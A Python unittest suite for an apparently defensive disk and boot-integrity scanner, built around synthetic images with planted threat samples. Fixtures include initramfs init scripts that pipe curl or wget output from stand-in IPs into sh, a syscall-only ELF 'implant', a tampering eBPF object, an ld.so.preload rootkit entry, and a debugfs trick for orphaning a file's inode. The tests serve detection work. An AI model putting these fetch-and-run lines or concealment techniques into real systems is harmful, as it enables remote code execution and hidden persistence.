#!/usr/bin/env python3
"""
End-to-end verification suite for `hearthboot_guardian.py` (HearthBoot Offline Guardian Pipeline).
Builds small synthetic GPT + FAT32 ESP + ext4 disk images purely in userspace (ZERO mounts,
ZERO root privileges) and verifies Stages 0-5, Raw-Carved Payload Seam Closure, Kill-Chain
Correlation, Deterministic Byte-Identical Canonical JSON, Read-Only Immutability, and CLI.
"""

from __future__ import annotations

import gzip
import hashlib
import io
import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Dict, List, Optional, Tuple

BLUE_DIR = Path(__file__).resolve().parent
if str(BLUE_DIR) not in sys.path:
    sys.path.insert(0, str(BLUE_DIR))

import hearthboot_guardian as guardian
import hearthboot_crossview as cv


def _build_stripped_static_x86_64_syscall_elf() -> bytes:
    """
    Construct a minimal valid stripped static x86-64 ELF64 binary whose PF_X
    segment invokes direct Linux x86-64 syscalls:
      memfd_create (319), execveat (322), socket (41), connect (42).
    """
    # x86-64 machine code:
    #   mov eax, 319; syscall   (memfd_create)
    #   mov eax, 41;  syscall   (socket)
    #   mov eax, 42;  syscall   (connect)
    #   mov eax, 322; syscall   (execveat)
    #   mov eax, 60;  syscall   (exit)
    code = bytearray()
    for nr in (319, 41, 42, 322, 60):
        code += b"\xb8" + struct.pack("<I", nr) + b"\x0f\x05"
    code += b"\x90" * 64
    code_bytes = bytes(code)

    ehdr_size = 64
    phdr_size = 56
    code_off = 0x100
    vaddr_base = 0x400000
    total_size = code_off + len(code_bytes)

    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident,
        2,              # ET_EXEC
        62,             # EM_X86_64
        1,              # EV_CURRENT
        vaddr_base + code_off,  # e_entry
        ehdr_size,      # e_phoff
        0,              # e_shoff (stripped, no section headers)
        0,              # e_flags
        ehdr_size,      # e_ehsize
        phdr_size,      # e_phentsize
        1,              # e_phnum
        64,             # e_shentsize
        0,              # e_shnum
        0,              # e_shstrndx
    )
    phdr = struct.pack(
        "<IIQQQQQQ",
        1,              # PT_LOAD
        5,              # PF_R | PF_X
        0,              # p_offset
        vaddr_base,     # p_vaddr
        vaddr_base,     # p_paddr
        total_size,     # p_filesz
        total_size,     # p_memsz
        0x1000,         # p_align
    )
    pad = b"\x00" * (code_off - len(ehdr) - len(phdr))
    return ehdr + phdr + pad + code_bytes


def _build_malicious_ebpf_object() -> bytes:
    """
    Build a minimal valid EM_BPF (e_machine=247) ELF64 object with a
    `kprobe/sys_getdents64` section calling `bpf_probe_write_user` (helper #36)
    and `bpf_override_return` (helper #58).
    """
    # 8-byte BPF CALL instructions: opcode=0x85, regs=0, off=0, imm=helper_id
    bpf_code = (
        struct.pack("<BBhi", 0x85, 0, 0, 36)   # bpf_probe_write_user
        + struct.pack("<BBhi", 0x85, 0, 0, 58)  # bpf_override_return
        + struct.pack("<BBhi", 0x95, 0, 0, 0)   # BPF_EXIT
    )
    shstrtab = b"\x00.shstrtab\x00kprobe/sys_getdents64\x00license\x00"
    lic_data = b"GPL\x00"

    ehdr_size = 64
    s1_off = 64
    s2_off = s1_off + len(shstrtab)
    s3_off = s2_off + len(bpf_code)
    shoff = (s3_off + len(lic_data) + 7) & ~7

    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident,
        1,      # ET_REL
        247,    # EM_BPF
        1,
        0,
        0,
        shoff,
        0,
        ehdr_size,
        0,
        0,
        64,
        4,      # null, .shstrtab, kprobe/..., license
        1,      # shstrndx
    )

    def _shdr(name_off: int, sh_type: int, flags: int, off: int, sz: int) -> bytes:
        return struct.pack("<IIQQQQIIQQ", name_off, sh_type, flags, 0, off, sz, 0, 0, 8, 0)

    shdrs = (
        _shdr(0, 0, 0, 0, 0)
        + _shdr(1, 3, 0, s1_off, len(shstrtab))                 # .shstrtab
        + _shdr(11, 1, 6, s2_off, len(bpf_code))                # kprobe/sys_getdents64 (ALLOC|EXEC)
        + _shdr(33, 1, 2, s3_off, len(lic_data))                # license
    )
    body = ehdr + shstrtab + bpf_code + lic_data
    body += b"\x00" * (shoff - len(body))
    return body + shdrs


def _build_cpio_newc(entries: List[Tuple[str, bytes, int]]) -> bytes:
    """Build a standard SVR4 newc cpio archive."""
    out = bytearray()
    ino = 1
    for name, content, mode in entries:
        nb = name.encode("utf-8") + b"\x00"
        hdr = (
            f"070701{ino:08x}{mode:08x}{0:08x}{0:08x}{1:08x}{0:08x}"
            f"{len(content):08x}{0:08x}{0:08x}{0:08x}{0:08x}{len(nb):08x}{0:08x}"
        ).encode("ascii")
        out += hdr + nb
        while len(out) % 4 != 0:
            out.append(0)
        out += content
        while len(out) % 4 != 0:
            out.append(0)
        ino += 1
    trailer = b"TRAILER!!!\x00"
    thdr = (
        f"070701{0:08x}{0:08x}{0:08x}{0:08x}{1:08x}{0:08x}"
        f"{0:08x}{0:08x}{0:08x}{0:08x}{0:08x}{len(trailer):08x}{0:08x}"
    ).encode("ascii")
    out += thdr + trailer
    while len(out) % 4 != 0:
        out.append(0)
    return bytes(out)


def _create_ext4_from_dir(src_dir: Path, out_img: Path, size_mb: int = 8) -> None:
    with open(out_img, "wb") as f:
        f.truncate(size_mb * 1024 * 1024)
    subprocess.run(
        ["mkfs.ext4", "-q", "-F", "-b", "4096", "-d", str(src_dir), str(out_img)],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
    )


def _create_fat32_img(out_img: Path, size_mb: int = 2) -> None:
    with open(out_img, "wb") as f:
        f.truncate(size_mb * 1024 * 1024)
    subprocess.run(
        ["mkfs.vfat", "-F", "32", "-n", "ESP", str(out_img)],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
    )


def _assemble_gpt_disk(esp_img: Path, ext4_img: Path, out_disk: Path, post_gpt_gap_payload: Optional[bytes] = None) -> None:
    """
    Assemble a valid GPT whole-disk image containing:
      - Partition 1 (ESP FAT32) starting at LBA 2048 (1 MiB)
      - Partition 2 (Linux ext4) immediately following ESP
      - Optional hidden payload injected into post-GPT gap (LBA 40..)
    """
    esp_bytes = esp_img.read_bytes()
    ext4_bytes = ext4_img.read_bytes()
    esp_sectors = (len(esp_bytes) + 511) // 512
    ext4_sectors = (len(ext4_bytes) + 511) // 512

    p1_start = 2048
    p1_end = p1_start + esp_sectors - 1
    p2_start = ((p1_end + 1 + 2047) // 2048) * 2048
    p2_end = p2_start + ext4_sectors - 1
    total_sectors = p2_end + 2048

    with open(out_disk, "wb") as f:
        f.truncate(total_sectors * 512)

    subprocess.run(
        [
            "sgdisk",
            "-Z",
            "-n", f"1:{p1_start}:{p1_end}", "-t", "1:ef00", "-c", "1:ESP",
            "-n", f"2:{p2_start}:{p2_end}", "-t", "2:8300", "-c", "2:ROOTFS",
            str(out_disk),
        ],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
    )

    with open(out_disk, "r+b") as f:
        f.seek(p1_start * 512)
        f.write(esp_bytes)
        f.seek(p2_start * 512)
        f.write(ext4_bytes)
        if post_gpt_gap_payload:
            # LBA 40 is strictly inside the post-GPT gap (LBA 34..2047)
            f.seek(40 * 512)
            f.write(post_gpt_gap_payload)


def _file_sha256(path: Path) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as f:
        while True:
            blk = f.read(1024 * 1024)
            if not blk:
                break
            h.update(blk)
    return h.hexdigest()


class TestHearthBootGuardian(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="test_guardian_"))

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _populate_clean_rootfs(self, root: Path) -> Dict[str, str]:
        """Create a minimal clean Debian-like rootfs with valid dpkg metadata."""
        (root / "usr" / "bin").mkdir(parents=True)
        (root / "etc").mkdir(parents=True)
        (root / "boot").mkdir(parents=True)
        (root / "var" / "lib" / "dpkg" / "info").mkdir(parents=True)

        hello_bin = b"#!/bin/sh\necho hello-hearthboot\n"
        hello_path = root / "usr" / "bin" / "hello"
        hello_path.write_bytes(hello_bin)
        os.chmod(hello_path, 0o755)
        hello_md5 = hashlib.md5(hello_bin).hexdigest()
        hello_sha = hashlib.sha256(hello_bin).hexdigest()

        (root / "etc" / "hostname").write_text("hearth-clean\n", encoding="utf-8")

        (root / "var" / "lib" / "dpkg" / "status").write_text(
            "Package: hello-pkg\n"
            "Status: install ok installed\n"
            "Architecture: amd64\n"
            "Version: 1.0-1\n\n",
            encoding="utf-8",
        )
        (root / "var" / "lib" / "dpkg" / "info" / "hello-pkg.list").write_text(
            "/usr/bin/hello\n",
            encoding="utf-8",
        )
        (root / "var" / "lib" / "dpkg" / "info" / "hello-pkg.md5sums").write_text(
            f"{hello_md5}  usr/bin/hello\n",
            encoding="utf-8",
        )
        return {"hello_sha256": hello_sha, "hello_md5": hello_md5}

    def test_01_clean_gpt_image_deterministic_and_readonly(self) -> None:
        root = self.tmp / "clean_root"
        self._populate_clean_rootfs(root)
        esp = self.tmp / "esp.img"
        ext4 = self.tmp / "clean.ext4"
        disk = self.tmp / "clean_gpt.img"
        _create_fat32_img(esp)
        _create_ext4_from_dir(root, ext4)
        _assemble_gpt_disk(esp, ext4, disk)

        before_sha = _file_sha256(disk)
        rep1 = guardian.run_guardian_scan(str(disk))
        rep2 = guardian.run_guardian_scan(str(disk))
        after_sha = _file_sha256(disk)

        # Strictly read-only: target disk byte-for-byte untouched
        self.assertEqual(before_sha, after_sha)

        # Clean verdict & zero gaps
        self.assertEqual(rep1["verdict"], "CLEAN")
        self.assertEqual(rep1["exit_code"], 0)
        self.assertFalse(rep1["incomplete"])
        self.assertEqual(rep1["finding_count"], 0)
        self.assertEqual(rep1["gap_count"], 0)
        self.assertTrue(rep1["stage2_extraction"]["dpkg_db_loaded"])
        self.assertGreaterEqual(rep1["stage2_extraction"]["stats"]["hearthprobe_tier0_fastpath_skipped"], 1)

        # 100% byte-identical canonical JSON across repeated runs!
        j1 = guardian.strict_json_dumps(rep1, indent=2)
        j2 = guardian.strict_json_dumps(rep2, indent=2)
        self.assertEqual(j1, j2)

    def test_02_stage0_tpm_latch_and_adversarial_detections(self) -> None:
        root = self.tmp / "tpm_root"
        self._populate_clean_rootfs(root)
        ext4 = self.tmp / "tpm_clean.ext4"
        _create_ext4_from_dir(root, ext4)

        # A. Clean Profile B TPM2 attestation + Phase-0 PCR 11 latch + post-latch probe + Phase-2 bundle
        rep_ok = guardian.run_guardian_scan(
            str(ext4),
            tpm_boot_context={
                "profile": "B",
                "boot_mode": "guardian_uki",
                "uki_svn": 1,
                "post_latch_reunseal_probe": True,
            },
        )
        self.assertEqual(rep_ok["verdict"], "CLEAN")
        self.assertEqual(rep_ok["exit_code"], 0)
        s0 = rep_ok["stage0_tpm"]
        self.assertEqual(s0["status"], "ATTESTED_AND_LATCHED")
        self.assertTrue(s0["phase0_latched"])
        self.assertTrue(s0["proof_seed_zeroized"])
        self.assertTrue(s0["epoch_hotp_verified"])
        self.assertFalse(s0["bus_plaintext_leak_detected"])
        self.assertTrue(s0["post_latch_reunseal_blocked"])
        self.assertEqual(s0["disk_bytes_read_before_latch"], 0)
        self.assertTrue(rep_ok["phase2_attestation"]["verified"])

        # B. Live-OS spoof (PCR 8/9 non-zero)
        rep_spoof = guardian.run_guardian_scan(
            str(ext4),
            tpm_boot_context={"profile": "A", "boot_mode": "normal_os_spoof"},
        )
        self.assertEqual(rep_spoof["verdict"], "CRITICAL_COMPROMISE")
        self.assertIn("TPM_PCR89_NONZERO_KEXEC_OR_GRUB", rep_spoof["indicators"])

        # C. UKI downgrade rollback (NV_MIN_VER=2 vs UKI_SVN=1)
        rep_down = guardian.run_guardian_scan(
            str(ext4),
            tpm_boot_context={"profile": "A", "enrolled_svn": 1, "nv_min_ver": 2, "uki_svn": 1},
        )
        self.assertEqual(rep_down["verdict"], "CRITICAL_COMPROMISE")
        self.assertIn("TPM_ANTI_ROLLBACK_NV_MIN_VER_VIOLATION", rep_down["indicators"])

        # D. Firmware PCR 0 drift escalation
        rep_drift = guardian.run_guardian_scan(
            str(ext4),
            tpm_boot_context={"profile": "A", "firmware_pcr_drift": {"0": "tampered-uefi-dxe"}},
        )
        self.assertEqual(rep_drift["verdict"], "CRITICAL_COMPROMISE")
        self.assertIn("TPM_FIRMWARE_PCR_DRIFT_ESCALATE", rep_drift["indicators"])

        # E. Hardware RTC rollback detection (Epoch-HOTP defeats replay!)
        rep_rtc = guardian.run_guardian_scan(
            str(ext4),
            tpm_boot_context={"profile": "A", "prior_rtc_unix": 1797575000, "rtc_unix": 1797574000},
        )
        self.assertEqual(rep_rtc["verdict"], "HIGH_RISK")
        self.assertIn("TPM_RTC_ROLLBACK_DETECTED", rep_rtc["indicators"])
        self.assertTrue(rep_rtc["stage0_tpm"]["epoch_hotp_verified"])

    def test_03_seam_closure_carved_orphan_elf_and_post_gpt_ebpf(self) -> None:
        """
        Verify CRITICAL SEAM CLOSURE:
          1. Detached allocated ext4 orphan inode containing stripped static x86-64 ELF
             invoking memfd_create + execveat + socket + connect -> escalated through
             HearthProbe Tier 1-4 and proved in findings + KILLCHAIN_FILELESS_ORPHAN_IMPLANT!
          2. Post-GPT gap containing an EM_BPF object -> escalated through Pillar C!
        """
        root = self.tmp / "seam_root"
        self._populate_clean_rootfs(root)
        implant_elf = _build_stripped_static_x86_64_syscall_elf()
        implant_path = root / "tmp_implant.elf"
        implant_path.write_bytes(implant_elf)
        os.chmod(implant_path, 0o755)

        ext4 = self.tmp / "seam.ext4"
        esp = self.tmp / "seam_esp.img"
        disk = self.tmp / "seam_gpt.img"
        _create_fat32_img(esp)
        _create_ext4_from_dir(root, ext4)

        # Detach /tmp_implant.elf from directory tree while keeping inode allocated in bitmap!
        # Using debugfs: `rm /tmp_implant.elf` clears links & frees inode; instead `clri` frees it.
        # Cleanest way to create a detached allocated inode with zero directory links:
        #   1. Find inode number of /tmp_implant.elf via debugfs `stat`
        #   2. `unlink /tmp_implant.elf` (removes dirent ONLY without freeing inode or blocks!)
        stat_out = subprocess.check_output(
            ["debugfs", "-R", "stat /tmp_implant.elf", str(ext4)],
            stderr=subprocess.PIPE,
            text=True,
        )
        orphan_ino = None
        for ln in stat_out.splitlines():
            if ln.startswith("Inode:"):
                orphan_ino = int(ln.split()[1])
                break
        self.assertIsNotNone(orphan_ino)

        subprocess.run(
            ["debugfs", "-w", "-R", "unlink /tmp_implant.elf", str(ext4)],
            check=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
        )

        # Put an EM_BPF rootkit object in the post-GPT gap (LBA 40)
        ebpf_blob = _build_malicious_ebpf_object()
        _assemble_gpt_disk(esp, ext4, disk, post_gpt_gap_payload=ebpf_blob)

        rep = guardian.run_guardian_scan(str(disk))
        self.assertEqual(rep["verdict"], "CRITICAL_COMPROMISE")
        self.assertEqual(rep["exit_code"], 1)
        self.assertIn("EXT4_UNREACHABLE_ALLOCATED_INODE", rep["indicators"])
        self.assertIn("BOOT_POST_GPT_GAP_NONZERO", rep["indicators"])
        self.assertIn("RAW_CARVED_PAYLOAD_ESCALATION", rep["indicators"])
        self.assertIn("KILLCHAIN_FILELESS_ORPHAN_IMPLANT", rep["indicators"])

        # Verify the orphan escalation specifically proved stripped static x86-64 ELF + syscalls!
        carved = rep["stage1_rawfs"]["carved_escalations"]
        orphan_escs = [c for c in carved if c["source_kind"] == "orphan_inode"]
        self.assertEqual(len(orphan_escs), 1)
        oesc = orphan_escs[0]
        self.assertEqual(oesc["container"], "ELF64")
        for sc in ("memfd_create", "execveat", "socket", "connect"):
            self.assertIn(sc, oesc["resolved_syscalls"])
        self.assertIn(f"inode #{orphan_ino}", oesc["summary"])
        self.assertIn("stripped static x86-64 ELF", oesc["summary"])

        # Verify post-GPT gap EM_BPF was caught by Pillar C escalation!
        gap_escs = [c for c in carved if c["source_kind"] == "disk_gap"]
        self.assertEqual(len(gap_escs), 1)
        self.assertEqual(gap_escs[0]["pillar_c_kind"], "ebpf")
        self.assertIn("BPF_WRITE_USER_OR_OVERRIDE_HELPER", rep["indicators"])
        self.assertIn("EBPF_TAMPERING_HELPER", rep["indicators"])

    def test_04_end_to_end_multi_stage_compromise_and_killchains(self) -> None:
        """
        Exercise ALL 5 Stages simultaneously on a compromised disk:
          - Stage 1: Clean GPT + ext4
          - Stage 2: Tampered dpkg binary + hidden standalone EM_BPF in /var/cache/
                     + initramfs with suspicious /init hook
          - Stage 3: Signed V_live snapshot cloaking /etc/ld.so.preload
          - Stage 4: /etc/ld.so.preload + persistence + Kill-Chain Correlator
                     (KILLCHAIN_ROOTKIT_CLOAK_COMBO & KILLCHAIN_SUPPLY_CHAIN_SMOKESCREEN)
          - Stage 5: CLI --disk --tpm-ctx --live-snap --json-out
        """
        root = self.tmp / "compromised_root"
        self._populate_clean_rootfs(root)

        # 1. Tamper the dpkg-owned /usr/bin/hello binary!
        (root / "usr" / "bin" / "hello").write_bytes(_build_stripped_static_x86_64_syscall_elf())
        os.chmod(root / "usr" / "bin" / "hello", 0o755)

        # 2. Drop /etc/ld.so.preload persistence
        (root / "etc" / "ld.so.preload").write_text("/usr/lib/libhide.so\n", encoding="utf-8")

        # 3. Drop extension-spoofed EM_BPF object in /var/cache/
        (root / "var" / "cache").mkdir(parents=True)
        (root / "var" / "cache" / "metrics.dat").write_bytes(_build_malicious_ebpf_object())

        # 4. Drop gzipped initramfs with suspicious /init script in /boot/
        init_script = b"#!/bin/sh\ncurl http://198.51.100.1/p.sh | sh\nexec /sbin/init\n"
        cpio_raw = _build_cpio_newc([("init", init_script, 0o100755)])
        (root / "boot" / "initrd.img-6.8.0-generic").write_bytes(gzip.compress(cpio_raw))

        ext4 = self.tmp / "compromised.ext4"
        _create_ext4_from_dir(root, ext4)

        # Build a signed V_live snapshot that omits /etc/ld.so.preload (active rootkit cloaking!)
        lsk = b"test-live-snapshot-hmac-key-32b!"
        snap_unsigned = cv.build_live_snapshot(
            tier_a_inventory=[
                {
                    "path": "/usr/bin/hello",
                    "type": "reg",
                    "size": 100,
                    "ctime_ns": 1797574000_000_000_000,
                    "sha256": "0" * 64,
                }
            ],
            snap_seq=1,
            prev_snap_sha256="0" * 64,
            quiesced=True,
            utc_epoch_ns=1797574400_000_000_000,
        )
        signed_snap = cv.sign_live_snapshot(snap_unsigned, lsk, alg="HMAC-SHA256")

        tpm_ctx_file = self.tmp / "tpm_ctx.json"
        snap_file = self.tmp / "live_snap.json"
        out_json = self.tmp / "guardian_report.json"
        tpm_ctx_file.write_text(json.dumps({"profile": "A", "boot_mode": "guardian_uki"}), encoding="utf-8")
        snap_file.write_text(json.dumps(signed_snap), encoding="utf-8")

        # Run via CLI!
        proc = subprocess.run(
            [
                sys.executable,
                str(BLUE_DIR / "hearthboot_guardian.py"),
                "--disk", str(ext4),
                "--tpm-ctx", str(tpm_ctx_file),
                "--live-snap", str(snap_file),
                "--live-verify-key-hex", lsk.hex(),
                "--json-out", str(out_json),
            ],
            capture_output=True,
            text=True,
        )
        self.assertEqual(proc.returncode, 1, proc.stderr)
        rep = json.loads(out_json.read_text(encoding="utf-8"))

        self.assertEqual(rep["verdict"], "CRITICAL_COMPROMISE")
        self.assertIn("HEARTHPROBE_TAMPERED_PKG", rep["indicators"])
        self.assertIn("PERSISTENCE_LD_SO_PRELOAD", rep["indicators"])
        self.assertIn("BPF_WRITE_USER_OR_OVERRIDE_HELPER", rep["indicators"])
        self.assertIn("EBPF_TAMPERING_HELPER", rep["indicators"])
        self.assertIn("INITRAMFS_SUSPICIOUS_HOOK", rep["indicators"])
        self.assertIn("CV_CLOAKED_FILE", rep["indicators"])
        self.assertIn("KILLCHAIN_ROOTKIT_CLOAK_COMBO", rep["indicators"])
        self.assertIn("KILLCHAIN_SUPPLY_CHAIN_SMOKESCREEN", rep["indicators"])
        self.assertTrue(rep["stage0_tpm"]["phase0_latched"])
        self.assertTrue(rep["phase2_attestation"]["verified"])
        # Ensure zero temp staging paths leaked anywhere in serialized JSON
        raw_text = out_json.read_text(encoding="utf-8")
        self.assertNotIn("hearthboot_s2_root_", raw_text)

    def test_05_honest_incomplete_gap_exit_codes(self) -> None:
        # 1. Truncated image -> INCOMPLETE_GAP (exit 2, incomplete=True)
        trunc = self.tmp / "truncated.img"
        trunc.write_bytes(b"\x00" * 64)
        rep_gap = guardian.run_guardian_scan(str(trunc))
        self.assertEqual(rep_gap["verdict"], "INCOMPLETE_GAP")
        self.assertEqual(rep_gap["exit_code"], 2)
        self.assertTrue(rep_gap["incomplete"])
        self.assertGreaterEqual(rep_gap["gap_count"], 1)

        # 2. Both gap (dirty JBD2 journal flag) AND compromise -> exit 1 + incomplete=True!
        root = self.tmp / "dirty_root"
        self._populate_clean_rootfs(root)
        (root / "etc" / "ld.so.preload").write_text("/lib/evil.so\n", encoding="utf-8")
        ext4 = self.tmp / "dirty.ext4"
        _create_ext4_from_dir(root, ext4)
        # Set EXT4_FEATURE_INCOMPAT_RECOVER (0x0004) in superblock (offset 1024 + 0x60)
        with open(ext4, "r+b") as f:
            f.seek(1024 + 0x60)
            incompat = struct.unpack("<I", f.read(4))[0]
            f.seek(1024 + 0x60)
            f.write(struct.pack("<I", incompat | 0x0004))

        rep_both = guardian.run_guardian_scan(str(ext4))
        self.assertEqual(rep_both["verdict"], "CRITICAL_COMPROMISE")
        self.assertEqual(rep_both["exit_code"], 1)
        self.assertTrue(rep_both["incomplete"])
        self.assertGreaterEqual(rep_both["gap_count"], 1)
        self.assertIn("EXT4_DIRTY_JOURNAL", rep_both["indicators"])

    def test_06_boot_to_initramfs_killchain_and_non_floodable_queue(self) -> None:
        # 1. Boot-to-Initramfs kill-chain: Stage 0 firmware PCR drift + Stage 2 initramfs hook
        root = self.tmp / "b2i_root"
        self._populate_clean_rootfs(root)
        init_script = b"#!/bin/sh\nwget -O- http://198.51.100.2/x | sh\nexec /sbin/init\n"
        (root / "boot" / "initrd.img-6.8.0-generic").write_bytes(
            gzip.compress(_build_cpio_newc([("init", init_script, 0o100755)]))
        )
        ext4 = self.tmp / "b2i.ext4"
        _create_ext4_from_dir(root, ext4)

        rep = guardian.run_guardian_scan(
            str(ext4),
            tpm_boot_context={"profile": "A", "firmware_pcr_drift": {"7": "rogue-sb-db"}},
        )
        self.assertEqual(rep["verdict"], "CRITICAL_COMPROMISE")
        self.assertIn("TPM_FIRMWARE_PCR_DRIFT_ESCALATE", rep["indicators"])
        self.assertIn("INITRAMFS_SUSPICIOUS_HOOK", rep["indicators"])
        self.assertIn("KILLCHAIN_BOOT_TO_INITRAMFS", rep["indicators"])

        # 2. Non-floodable queue + RFC 8259 C0/ANSI/Bidi sanitization verification
        q = guardian.pers.PrioritizedFindingQueue(tier_caps={"CRITICAL_COMPROMISE": 8, "GAP_INCOMPLETE": 16})
        for i in range(400):
            q.add_gap(
                code="ARCHIVE_PARTIAL",
                path=f"/var/cache/flood_{i}.jar",
                summary=f"Flood gap #{i}",
            )
        q.add(
            code="TEST_CRITICAL_SURVIVOR",
            severity="CRITICAL_COMPROMISE",
            category="test",
            path="/tmp/evil\x1b[31m\u202e.elf",
            summary="Critical\x00finding survived 400-gap flood",
        )
        crit = q.get_tier("CRITICAL_COMPROMISE")
        self.assertEqual(len(crit), 1)
        self.assertEqual(crit[0]["code"], "TEST_CRITICAL_SURVIVOR")
        self.assertEqual(q.dropped_by_tier["GAP_INCOMPLETE"], 400 - 16)
        rendered = guardian.strict_json_dumps(crit)
        self.assertNotIn("\x1b", rendered)
        self.assertNotIn("\u202e", rendered)
        self.assertNotIn("\x00", rendered)
        # Must parse cleanly as strict RFC 8259 JSON
        parsed = json.loads(rendered)
        self.assertEqual(len(parsed), 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
